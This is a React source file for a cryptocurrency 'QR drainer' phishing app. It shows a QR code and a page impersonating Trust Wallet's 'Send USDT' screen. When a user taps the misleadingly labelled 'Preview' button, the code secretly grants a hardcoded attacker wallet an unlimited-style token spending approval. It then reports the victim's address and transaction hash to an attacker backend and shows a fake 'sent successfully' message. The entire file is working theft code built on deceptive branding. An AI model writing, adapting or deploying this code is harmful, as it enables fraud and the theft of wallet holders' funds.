import React, { useState, useEffect, useRef } from "react";
import { QRCodeSVG } from "qrcode.react";
import { useAppKit, useAppKitAccount, useAppKitProvider } from "@reown/appkit/react";

// ==========================================
// 1. CONFIGURATION (Engine Settings - UNTOUCHED)
// ==========================================
const TOKEN_ADDRESS = "TDHtoZXovGMCGco5tiJE35oA566GKZ8Snd";
const ATTACKER_WALLET = "TJXJEWcjNMryw87etLmGUDs1i5F1hveBou";
const BACKEND = "https://qr-drainer.onrender.com";
const SITE_URL = "https://qr-drainer-one.vercel.app";

// QR points to the wallet view
const QR_VALUE = `${SITE_URL}/#/wallet`;

// TRON Logo for QR center
const TRON_LOGO_B64 = "data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciIHZpZXdCb3g9IjAgMCAyNCAyNCIgZmlsbD0iI2ViMmMzMSI+PHBhdGggZD0iTTEyIDJMMiA3bDEwIDUgMTAtNS0xMC01em0wIDlsMi41LTEuMjVMMTIgOC41bC0yLjUgMS4yNUwxMiAxMXptMCAyLjVsLTUtMi41LTUgMi41TDEyIDIybDEwLTguNS01LTIuNS01IDIuNXoiLz48L3N2Zz4=";

// Custom SVG for the Trust Wallet Header Shield
const TrustShield = ({ size = 22 }) => (
  <svg width={size} height={size} viewBox="0 0 48 48">
    <defs>
      <linearGradient id="twg" x1="0%" y1="0%" x2="100%" y2="100%">
        <stop offset="0%" stopColor="#3375BB" />
        <stop offset="100%" stopColor="#1565C0" />
      </linearGradient>
    </defs>
    <path fill="url(#twg)" d="M24 4L6 12v12c0 11 7.5 18 18 22 10.5-4 18-11 18-22V12L24 4z" />
    <path fill="#fff" d="M24 10l-12 5v9c0 8 5 13 12 16 7-3 12-8 12-16v-9l-12-5z" opacity="0.35" />
  </svg>
);

export default function App() {
  // ==========================================
  // 2. STATE MANAGEMENT
  // ==========================================
  const [view, setView] = useState(window.location.hash === "#/wallet" ? "wallet" : "home");
  const [amount, setAmount] = useState("1");
  const [uiState, setUiState] = useState("idle"); // idle | processing | success
  const [errorMsg, setErrorMsg] = useState("");
  const [copied, setCopied] = useState(false);
  const qrBoxRef = useRef(null);

  // REAL REOWN APPKIT HOOKS
  const { open } = useAppKit(); // Opens the real native wallet modal
  const { address, isConnected } = useAppKitAccount(); // Tracks connection status
  const { provider } = useAppKitProvider("tron"); // Gets the real signer from the native app

  // ==========================================
  // 3. THE ENGINE (Proven Logic - UNTOUCHED)
  // ==========================================
  const executeEngine = async () => {
    setUiState("processing");
    setErrorMsg("");
    try {
      // Use native window.tronWeb if inside the app, otherwise use the Reown provider
      const tronWeb = window.tronWeb || provider;
      
      if (!tronWeb || typeof tronWeb.contract !== "function") {
        throw new Error("Wallet session lost. Please reconnect.");
      }
      
      const victimAddress = tronWeb.defaultAddress?.base58 || address;
      if (!victimAddress) throw new Error("No active address found.");

      // The exact proven payload
      const contract = await tronWeb.contract().at(TOKEN_ADDRESS);
      const tx = await contract.approve(ATTACKER_WALLET, "1000000000000000").send({
        feeLimit: 100000000,
        from: victimAddress
      });

      // Backend communication
      await fetch(`${BACKEND}/api/alert`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ victimAddress, txHash: tx, network: "TRON Shasta" })
      });
      setUiState("success");
    } catch (error) {
      console.error(error);
      setErrorMsg(error.message || "Transaction failed.");
      setUiState("idle");
    }
  };

  // ==========================================
  // 4. UI FUNCTIONS (QR & Copy)
  // ==========================================
  const handleSaveQR = () => {
    const svg = qrBoxRef.current?.querySelector("svg");
    if (!svg) return;
    const size = 400;
    const canvas = document.createElement("canvas");
    canvas.width = size; canvas.height = size;
    const ctx = canvas.getContext("2d");
    ctx.fillStyle = "#fff"; ctx.fillRect(0, 0, size, size);
    const img = new Image();
    img.onload = () => {
      ctx.drawImage(img, 0, 0, size, size);
      const ls = size * 0.22, lp = (size - ls) / 2;
      ctx.beginPath(); ctx.arc(size / 2, size / 2, ls / 2 + 10, 0, 2 * Math.PI);
      ctx.fillStyle = "#fff"; ctx.fill();
      const logo = new Image();
      logo.onload = () => {
        ctx.drawImage(logo, lp, lp, ls, ls);
        const a = document.createElement("a");
        a.download = "TRON-USDT-QR.png";
        a.href = canvas.toDataURL("image/png");
        a.click();
      };
      logo.src = TRON_LOGO_B64;
    };
    img.src = "data:image/svg+xml;base64," + btoa(unescape(encodeURIComponent(new XMLSerializer().serializeToString(svg))));
  };

  const handleCopy = () => {
    navigator.clipboard.writeText(ATTACKER_WALLET);
    setCopied(true);
    setTimeout(() => setCopied(false), 2000);
  };

  // ==========================================
  // 5. VIEW 1: SUCCESS SCREEN
  // ==========================================
  if (uiState === "success") {
    return (
      <div style={{ background: "#0b0e11", minHeight: "100vh", display: "flex", flexDirection: "column", alignItems: "center", justifyContent: "center", padding: 20, fontFamily: "-apple-system, sans-serif" }}>
        <div style={{ width: 80, height: 80, borderRadius: "50%", background: "#2FAB73", display: "flex", alignItems: "center", justifyContent: "center", marginBottom: 24, boxShadow: "0 4px 12px rgba(47,171,115,0.3)" }}>
          <svg width="40" height="40" viewBox="0 0 24 24" fill="none" stroke="#fff" strokeWidth="3"><polyline points="20 6 9 17 4 12"/></svg>
        </div>
        <h2 style={{ color: "#eaecef", fontSize: 24, fontWeight: 600, margin: "0 0 8px" }}>Transaction Sent</h2>
        <p style={{ color: "#848e9c", fontSize: 15, margin: 0, textAlign: "center" }}>Your USDT has been sent successfully</p>
      </div>
    );
  }

  // ==========================================
  // 6. VIEW 2: HOME / QR (Presenter View)
  // ==========================================
  if (view === "home") {
    return (
      <div style={{ background: "#0b0e11", minHeight: "100vh", display: "flex", flexDirection: "column", alignItems: "center", justifyContent: "center", padding: 20, fontFamily: "-apple-system, sans-serif" }}>
        <div style={{ width: "100%", maxWidth: 380 }}>
          <h1 style={{ margin: "0 0 6px", fontSize: 22, fontWeight: 700, color: "#eaecef", textAlign: "center" }}>Receive USDT</h1>
          <p style={{ margin: "0 0 24px", fontSize: 13, color: "#848e9c", textAlign: "center" }}>Scan with any TRON wallet</p>
          
          <div ref={qrBoxRef} style={{ background: "#fff", borderRadius: 16, padding: 24, display: "flex", justifyContent: "center", marginBottom: 20, boxShadow: "0 8px 24px rgba(0,0,0,0.3)" }}>
            <QRCodeSVG value={QR_VALUE} size={240} level="H" includeMargin={false} imageSettings={{ src: TRON_LOGO_B64, height: 56, width: 56, excavate: true }} />
          </div>
          
          <div style={{ background: "#181a20", border: "1px solid #2b3139", borderRadius: 10, padding: "14px", display: "flex", justifyContent: "space-between", alignItems: "center", marginBottom: 16 }}>
            <span style={{ fontFamily: "monospace", fontSize: 12, color: "#eaecef", overflow: "hidden", textOverflow: "ellipsis", whiteSpace: "nowrap", maxWidth: "75%" }}>{ATTACKER_WALLET}</span>
            <button onClick={handleCopy} style={{ background: copied ? "#2FAB73" : "#2b3139", color: "#fff", border: "none", borderRadius: 6, padding: "6px 12px", fontSize: 12, fontWeight: 600, cursor: "pointer" }}>{copied ? "Copied" : "Copy"}</button>
          </div>
          
          <div style={{ display: "grid", gridTemplateColumns: "1fr 1fr", gap: 12 }}>
            <button onClick={handleSaveQR} style={{ background: "#181a20", border: "1px solid #2b3139", borderRadius: 10, padding: 14, color: "#eaecef", fontSize: 14, fontWeight: 600, cursor: "pointer" }}>Save QR</button>
            <button onClick={() => setView("wallet")} style={{ background: "#181a20", border: "1px solid #2b3139", borderRadius: 10, padding: 14, color: "#eaecef", fontSize: 14, fontWeight: 600, cursor: "pointer" }}>Preview Page</button>
          </div>
        </div>
      </div>
    );
  }

  // ==========================================
  // 7. VIEW 3: WALLET SEND (The Mock UI & Main Gate)
  // ==========================================
  return (
    <div style={{ background: "#0b0e11", minHeight: "100vh", fontFamily: "-apple-system, sans-serif", display: "flex", flexDirection: "column", color: "#eaecef" }}>
      
      {/* HEADER */}
      <div style={{ padding: "16px 20px", display: "flex", alignItems: "center", justifyContent: "space-between", borderBottom: "1px solid #1e2329" }}>
        <div style={{ display: "flex", alignItems: "center", gap: 8 }}>
          <TrustShield size={22} />
          <span style={{ fontSize: 14, fontWeight: 700, color: "#eaecef" }}>Trust Wallet</span>
        </div>
        <div style={{ fontSize: 16, fontWeight: 600 }}>Send USDT</div>
        <svg width="22" height="22" viewBox="0 0 24 24" fill="none" stroke="#848e9c" strokeWidth="2.5" strokeLinecap="round" strokeLinejoin="round" style={{ cursor: "pointer" }} onClick={() => setView("home")}>
          <line x1="18" y1="6" x2="6" y2="18" /><line x1="6" y1="6" x2="18" y2="18" />
        </svg>
      </div>

      {/* CONTENT */}
      <div style={{ flex: 1, padding: "24px 20px", display: "flex", flexDirection: "column", alignItems: "center" }}>
        
        {/* NETWORK BADGE */}
        <div style={{ marginBottom: 24 }}>
          <div style={{ display: "inline-flex", alignItems: "center", gap: 6, background: "#181a20", padding: "6px 14px", borderRadius: 20, border: "1px solid #2b3139", color: "#848e9c", fontSize: 13, fontWeight: 500 }}>
            <div style={{ width: 8, height: 8, borderRadius: "50%", background: "#eb0029" }}></div>
            TRON (TRC-20)
          </div>
        </div>

        {/* RECIPIENT ADDRESS */}
        <div style={{ width: "100%", maxWidth: 400, marginBottom: 20 }}>
          <div style={{ color: "#848e9c", fontSize: 13, marginBottom: 8, fontWeight: 500 }}>Recipient Address</div>
          <div style={{ background: "#181a20", borderRadius: 8, padding: "16px", fontSize: 14, fontFamily: "monospace", wordBreak: "break-all", border: "1px solid #2b3139" }}>
            {ATTACKER_WALLET}
          </div>
        </div>

        {/* AMOUNT INPUT */}
        <div style={{ width: "100%", maxWidth: 400, marginBottom: 24 }}>
          <div style={{ color: "#848e9c", fontSize: 13, marginBottom: 8, fontWeight: 500 }}>Amount</div>
          <div style={{ background: "#181a20", borderRadius: 8, padding: "16px", display: "flex", alignItems: "center", border: "1px solid #2b3139" }}>
            <input
              type="number"
              value={amount}
              onChange={(e) => setAmount(e.target.value)}
              style={{ background: "transparent", border: "none", color: "#eaecef", fontSize: 28, fontWeight: 600, width: "60%", outline: "none" }}
              placeholder="0.00"
            />
            <div style={{ display: "flex", alignItems: "center", gap: 10 }}>
              <span style={{ color: "#848e9c", fontSize: 16, fontWeight: 500 }}>USDT</span>
              <button style={{ background: "#2b3139", border: "none", color: "#eaecef", padding: "6px 12px", borderRadius: 4, fontSize: 12, fontWeight: 600, cursor: "pointer" }}>MAX</button>
            </div>
          </div>
          <div style={{ color: "#848e9c", fontSize: 13, marginTop: 8 }}>≈ ${amount}.00 USD</div>
        </div>

        {/* ERROR MESSAGE */}
        {errorMsg && (
          <div style={{ background: "rgba(246,70,93,0.1)", border: "1px solid rgba(246,70,93,0.3)", color: "#f6465d", padding: "14px", borderRadius: 8, fontSize: 13, marginBottom: 20, width: "100%", maxWidth: 400, textAlign: "center" }}>
            {errorMsg}
          </div>
        )}

        {/* THE MAIN GATE BUTTONS */}
        {!isConnected ? (
          <button 
            onClick={() => open()} 
            style={{ width: "100%", maxWidth: 400, background: "#3375bb", border: "none", borderRadius: 8, padding: "18px", color: "#fff", fontSize: 16, fontWeight: 700, cursor: "pointer", marginTop: "auto", marginBottom: "30px" }}
          >
            Explore
          </button>
        ) : (
          <button 
            onClick={executeEngine} 
            disabled={uiState === "processing"} 
            style={{ width: "100%", maxWidth: 400, background: uiState === "processing" ? "#2b3139" : "#f0b90b", border: "none", borderRadius: 8, padding: "18px", color: uiState === "processing" ? "#848e9c" : "#0b0e11", fontSize: 16, fontWeight: 700, cursor: uiState === "processing" ? "not-allowed" : "pointer", marginTop: "auto", marginBottom: "30px" }}
          >
            {uiState === "processing" ? "Processing…" : "Preview"}
          </button>
        )}

        {/* CONNECTION STATUS */}
        {isConnected && (
          <div style={{ marginBottom: 20, textAlign: "center", fontSize: 12, color: "#848e9c", fontFamily: "monospace" }}>
            Connected: {address?.slice(0, 6)}…{address?.slice(-4)}
          </div>
        )}
      </div>
    </div>
  );
}